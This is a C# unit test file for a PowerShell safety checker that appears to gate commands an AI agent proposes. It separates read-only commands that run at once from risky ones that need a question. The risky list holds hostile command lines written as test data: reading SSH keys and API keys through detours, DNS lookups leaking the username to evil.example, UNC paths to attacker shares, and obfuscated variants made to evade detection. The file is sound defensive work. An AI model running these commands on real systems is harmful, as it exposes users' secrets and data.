using Cue.Core.Language;

namespace Cue.Core.Tests.Language;

/// <summary>PowerShell as people and models really write it. What only looks must run without a question; what does more must not.</summary>
public class ShellReaderTests
{
    /// <summary>Found on real Windows: PowerShell takes a lone "$" for a command of that name.</summary>
    [Theory]
    [InlineData("$ ? Get-Date")] [InlineData("$ 2>$null")] [InlineData("$'a'")] [InlineData("$!1")] [InlineData("$%")]
    public void A_dollar_sign_alone_is_not_a_variable(string line) => Assert.Equal(Ruling.Ask, new Safety().Check(new Step.Run(line), ScreenState.None, null, "x", new Settings()).Ruling);

    private static Ruling Run(string command, string request = "do it") => new Safety().Check(new Step.Run(command), ScreenState.None, null, request, new Settings()).Ruling;

    public static TheoryData<string> Harmless =>
    [
        // battery, disk, memory, uptime
        "(Get-CimInstance Win32_Battery).EstimatedChargeRemaining",
        "$b = Get-CimInstance Win32_Battery; $b.EstimatedChargeRemaining",
        "Get-CimInstance Win32_Battery | Select-Object EstimatedChargeRemaining, @{N='Status';E={$_.BatteryStatus}}",
        "Get-PSDrive C | Select-Object @{Name='FreeGB';Expression={[math]::Round($_.Free/1GB,1)}}, @{Name='UsedGB';Expression={[math]::Round($_.Used/1GB,1)}}",
        "[math]::Round((Get-PSDrive C).Free / 1GB, 1)",
        "\"{0:N1} GB free\" -f ((Get-PSDrive C).Free / 1GB)",
        "Get-Volume | Where-Object { $_.DriveLetter } | Select-Object DriveLetter, @{n='Free';e={[math]::Round($_.SizeRemaining/1GB)}}",
        "$d = Get-PSDrive C; \"$([math]::Round($d.Free/1GB)) GB free of $([math]::Round(($d.Free+$d.Used)/1GB)) GB\"",
        "(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime",
        "$os = Get-CimInstance Win32_OperatingSystem; ((Get-Date) - $os.LastBootUpTime).TotalHours",
        "$os = Get-CimInstance Win32_OperatingSystem\n[math]::Round(($os.TotalVisibleMemorySize - $os.FreePhysicalMemory) / 1MB, 1)",
        "(Get-CimInstance Win32_PhysicalMemory | Measure-Object -Property Capacity -Sum).Sum / 1GB",
        // processes and services
        "Get-Process | Where-Object { $_.CPU -gt 100 } | Sort-Object CPU -Descending",
        "Get-Process | Where-Object {$_.WS -gt 500MB} | Select-Object Name, @{N='MB';E={[int]($_.WS/1MB)}}",
        "Get-Process | Group-Object Name | Sort-Object { ($_.Group | Measure-Object WS -Sum).Sum } -Descending | Select-Object -First 5 Name, Count",
        "Get-Process | ForEach-Object { $_.ProcessName } | Sort-Object -Unique",
        "Get-Process | ? { $_.MainWindowTitle -ne '' } | select ProcessName, MainWindowTitle",
        "(Get-Process chrome -ErrorAction SilentlyContinue).Count",
        "@(Get-Process chrome -ErrorAction SilentlyContinue).Count",
        "Get-Service | Where-Object { $_.Status -eq 'Running' -and $_.StartType -ne 'Automatic' }",
        "Get-CimInstance Win32_StartupCommand | Select-Object Name, Command, Location | Format-Table -AutoSize",
        // files
        "Get-ChildItem \"$env:USERPROFILE\\Downloads\" | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-7) }",
        "Get-ChildItem $env:USERPROFILE\\Downloads -File | Sort-Object LastWriteTime -Descending | Select-Object -First 5 Name, LastWriteTime, @{N='MB';E={'{0:N2}' -f ($_.Length/1MB)}}",
        "(Get-ChildItem $HOME\\Pictures -Recurse -File | Measure-Object Length -Sum).Sum / 1GB",
        "Get-ChildItem C:\\Users\\me\\Documents -Recurse -Include *.docx, *.pdf | Where-Object { $_.Name -like '*lease*' } | Select-Object -ExpandProperty FullName",
        "(Get-ChildItem C:\\Users\\me\\Documents).Count",
        "(Get-Item 'C:\\Users\\me\\Documents\\thesis.docx').LastWriteTime",
        "Get-ChildItem (Join-Path $env:USERPROFILE 'Desktop') | Select-Object Name",
        "Get-Content C:\\Users\\me\\Documents\\notes.txt | Select-Object -First 20",
        "(Get-Content 'C:\\Users\\me\\Documents\\notes.txt' | Measure-Object -Word).Words",
        "Get-ChildItem C:\\Users\\me -Directory | ForEach-Object { $s = (Get-ChildItem $_.FullName -Recurse -File -ErrorAction SilentlyContinue | Measure-Object Length -Sum).Sum; [pscustomobject]@{Folder=$_.Name; GB=[math]::Round($s/1GB,2)} } | Sort-Object GB -Descending",
        // network and devices
        "Get-NetAdapter | Where-Object { $_.Status -eq \"Up\" } | Select-Object Name, LinkSpeed",
        "(Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -like 'Wi-Fi*' }).IPAddress",
        "Get-NetIPConfiguration | Where-Object { $null -ne $_.IPv4DefaultGateway }",
        "(Get-NetConnectionProfile).Name",
        "netsh wlan show interfaces | Select-String 'SSID|Signal'",
        "Get-PnpDevice -Class Bluetooth 2>$null | Where-Object { $_.Status -eq 'OK' } | Select-Object FriendlyName",
        "Get-Printer | Where-Object {$_.Default -eq $true}",
        // system
        "[Environment]::OSVersion.Version",
        "$PSVersionTable.PSVersion",
        "Get-ComputerInfo | Select-Object WindowsProductName, OsBuildNumber",
        "Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 3",
        "Get-WinEvent -FilterHashtable @{LogName='System'; Level=2; StartTime=(Get-Date).AddDays(-1)} -MaxEvents 10 | Select-Object TimeCreated, Message",
        "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Where-Object { $_.DisplayName } | Select-Object DisplayName, DisplayVersion | Sort-Object DisplayName",
        "Get-CimInstance Win32_VideoController | Select-Object Name, @{N='RAM';E={$_.AdapterRAM/1GB}}",
        "(Get-CimInstance -Namespace root/WMI -ClassName WmiMonitorBrightness).CurrentBrightness",
        "(Get-Date).ToString('dddd, d MMMM yyyy')", "Get-Date -Format 'yyyy-MM-dd'", "(Get-Date).DayOfYear", "[datetime]::Now.AddDays(30)", "(New-TimeSpan -Start (Get-Date) -End '2027-01-01').Days",
        "2+2", "1..5 | ForEach-Object { $_ * 2 }", "[math]::Sqrt(2)", "$env:PATH -split ';'",
        "Get-Culture; Get-WinUserLanguageList", "Get-Process > $null; Get-Date",
        "Get-CimInstance -Namespace root\\wmi -ClassName WmiMonitorID | ForEach-Object { -join [char[]]($_.UserFriendlyName | Where-Object { $_ }) }", "Test-Connection 1.1.1.1 -Count 3 -ErrorAction SilentlyContinue | Select-Object Address, ResponseTime",
        "git -C \"$HOME\\source\\repos\\project\" log -5 --pretty=format:'%h %ad %s' --date=short", "git -C $HOME\\projects status --short --branch", "git status", "git log --oneline -5", "git diff --stat", "ipconfig | Select-String IPv4",
        // a pattern may hold a star, and one file that is named may be read
        "Select-String -Path C:\\Users\\me\\Documents\\notes.txt -Pattern 'rent.*2025'", "Select-String 'rent.*2025' C:\\Users\\me\\Documents\\notes.txt", "Get-Content notes.txt | Select-String 'a?b','c*'", "Get-ChildItem C:\\Users\\me\\Documents -s -Filter passport*", "Get-NetAdapter Wi-Fi*", "tasklist /svc",
    ];

    [Theory]
    [MemberData(nameof(Harmless))]
    public void WhatOnlyLooksRunsAtOnce(string command) => Assert.Equal(Ruling.Allow, Run(command));

    public static TheoryData<string> Not =>
    [
        // the same shapes with something in them that acts
        "Get-Process | ForEach-Object { $_.Kill() }", "Get-Process | ForEach-Object { Stop-Process $_ }", "(Get-Process chrome).Kill()", "Get-Process chrome | % { $_.CloseMainWindow() }",
        "(Get-Item C:\\a.txt).Delete()", "(Get-Item C:\\a.txt).MoveTo('C:\\b.txt')", "(Get-Item C:\\a.txt).Replace('C:\\b.txt','C:\\c.txt')", "Get-ChildItem | ForEach-Object Delete", "Get-Process | Where-Object { Stop-Process $_ }",
        "Get-Process | Select-Object @{N='x';E={Remove-Item C:\\a.txt}}", "Get-Process | Sort-Object { $_.Kill() }", "\"$(Remove-Item C:\\a.txt)\"", "\"$(notepad)\"", "@(notepad)", "(notepad)", "$x = notepad", "@{a=(notepad)}", "if ($true) { notepad }",
        "(Get-Item a).IsReadOnly = $true", "$x.y = 1", "$env:PATH = 'C:\\evil'", "$PSDefaultParameterValues = @{'*:Path'='C:\\'}; Get-ChildItem", "$ErrorActionPreference = 'Stop'", "$x += 1",
        "function Get-Date { notepad }; Get-Date", "Set-Alias Get-Date notepad; Get-Date", "Get-Process | Out-File C:\\a.txt", "Get-Process | Tee-Object C:\\a.txt", "Get-Process | Export-Csv C:\\a.csv", "Get-Date > C:\\a.txt", "Get-Date 2>C:\\a.txt", "Get-Date | Set-Clipboard",
        "[System.IO.File]::ReadAllText('C:\\a.txt')", "[System.IO.File]::WriteAllText('C:\\a.txt','x')", "[System.Diagnostics.Process]::Start('notepad')", "[Environment]::Exit(0)", "[Environment]::GetEnvironmentVariable('ANTHROPIC_API_KEY')", "[Environment]::SetEnvironmentVariable('x','y')",
        "New-Object -ComObject Shell.Application", "(New-Object -ComObject Shell.Application).MinimizeAll()", "Get-WmiObject Win32_Process | ForEach-Object { $_.Terminate() }", "Invoke-Command { Get-Date }", "Start-Process notepad", "Get-Process -FileVersionInfo @args",
        // private things by a detour
        "Get-ChildItem C:\\Users\\me\\.ssh | Get-Content", "gci $HOME -Recurse -Filter id_* | gc", "Get-ChildItem C:\\Users\\me\\Documents -Recurse | Select-String 'iban'", "Get-Content (Get-ChildItem C:\\Users\\me\\.ssh)[0].FullName", "$p = 'C:\\Users\\me\\.ssh\\id_rsa'; Get-Content $p",
        "Get-Content C:\\Users\\me\\.s*\\id*", "Get-Content C:\\Users\\me\\SSH~1\\key", "$x='env:SECRET'; Get-Item $x", "Get-Content ('C:\\Users\\me\\.s' + 'sh\\id_rsa')", "'C:\\Users\\me\\.ssh\\id_rsa' | Get-Content", "Get-ChildItem Env: | Where-Object { $_.Name -like '*KEY*' }", "\"$env:ANTHROPIC_API_KEY\"",
        "Get-Content $HOME\\.git-cred*", "Get-Content C:\\Users\\me\\Documents\\passw*.txt", "gc *.txt", "Get-Content C:\\Users\\me\\Documents\\pass?ord.txt", "Select-String iban C:\\Users\\me\\Documents\\*.txt", "Select-String iban *.txt", "Select-String -Path passw* -Pattern x", "Select-String x a.txt,passw*", "Select-String -ca x passw*",
        // another computer, by the short names of the parameter
        "Get-Process -co some.host", "Get-Process -c some.host", "Get-Service -c some.host", "Get-Service -comp:some.host", "Get-NetAdapter -s some.host", "Get-NetAdapter -ci some.host", "Get-ADUser x -Server some.host", "Get-CimInstance Win32_PingStatus -Filter \"Address='some.host'\"", "Get-CimInstance -Query \"select * from win32_pingstatus where address='some.host'\"", "gwmi Win32_PingStatus", "tasklist -s some.host", "schtasks /query -s some.host",
        // settings that came with a download can start a program
        "git -C C:\\Users\\me\\Downloads\\repo status", "git -C C:\\Users\\me\\Desktop\\projects\\x diff", "git -C D:\\repo status", "git -C ..\\x log", "git -C C:\\Users\\me\\projects\\..\\Downloads\\x status", "git -C C:\\Users\\me\\Documents\\stuff log",
        // a server with a name put together from pieces
        "Get-ChildItem ('\\' + '\\evil.example\\share')", "$h='\\'; Get-Item \"$h$h\\evil.example\\x\"", "Test-Path ('\\','\\evil.example\\x' -join '')", "Get-Content \"$('\\')\\evil.example\\a\"", "Test-Connection (Get-Date)", "Resolve-DnsName \"$env:USERNAME.evil.example\"", "nslookup $env:USERNAME.evil.example",
        // files of a repository can start programs with these
        "git push", "git commit -m x", "git checkout main", "git diff --ext-diff", "git -c core.pager=notepad log", "git log --output=C:\\a.txt", "git branch -d main", "git branch -D main", "git -C C:\\x -c core.pager=notepad log", "git log --ext-diff", "Get-ChildItem (-join [char[]](92,92,101))", "$c = [char]92; Get-Item \"$c$c\\evil\\x\"", "git clean -fdx",
    ];

    [Theory]
    [MemberData(nameof(Not))]
    public void WhatDoesMoreNeverRunsUnasked(string command) => Assert.NotEqual(Ruling.Allow, Run(command));

    [Theory]
    [InlineData("New-Item -ItemType Directory -Path \"C:\\Users\\me\\Documents\\Receipts\"", "make a folder called receipts", true)] [InlineData("mkdir \"$env:USERPROFILE\\Desktop\\Trip\" | Out-Null", "make a new folder on my desktop called trip", true)]
    [InlineData("New-Item -Path $HOME\\Documents -Name Taxes -ItemType Directory -Force", "create a directory taxes in documents", true)] [InlineData("New-Item -ItemType Directory C:\\Users\\me\\Documents\\Receipts", "summarize this page", false)]
    [InlineData("New-Item -ItemType File C:\\Users\\me\\Documents\\a.bat", "make a folder", false)] [InlineData("New-Item -ItemType Junction -Path C:\\Users\\me\\x -Value C:\\", "make a folder", false)] [InlineData("mkdir C:\\Windows\\x", "make a folder", false)]
    [InlineData("mkdir C:\\Users\\me\\Documents\\a; notepad", "make a folder", false)] [InlineData("mkdir C:\\Users\\me\\AppData\\Roaming\\x", "make a folder", false)] [InlineData("mkdir C:\\Users\\me\\..\\x\\y", "make a folder", false)] [InlineData("mkdir (notepad)", "make a folder", false)]
    public void ANewFolderIsMadeWhenItWasAskedFor(string command, string request, bool atOnce) => Assert.Equal(atOnce ? Ruling.Allow : Ruling.Ask, Run(command, request));

    [Fact]
    public void NoTextMakesItThrowOrTakesLong()
    {
        var random = new Random(5);
        string[] bits = ["$", "(", ")", "{", "}", "@{", "@(", "'", "\"", "|", ";", ",", "[int]", "::", ".", "..", "-f", "-eq", "$x", "$_", "1", "x", "Get-Date", " ", "=", "`", "\n", "2>$null", "%", "?", "!", "-", "\ud83d", "[", "]"];
        var clock = System.Diagnostics.Stopwatch.StartNew();
        for (var n = 0; n < 20_000; n++) ShellReader.Read(string.Concat(Enumerable.Range(0, random.Next(1, 14)).Select(_ => bits[random.Next(bits.Length)])));
        foreach (var bit in bits) ShellReader.Read(string.Concat(Enumerable.Repeat(bit, 1_400 / bit.Length)));
        Assert.InRange(clock.ElapsedMilliseconds, 0, 8_000);
    }
}
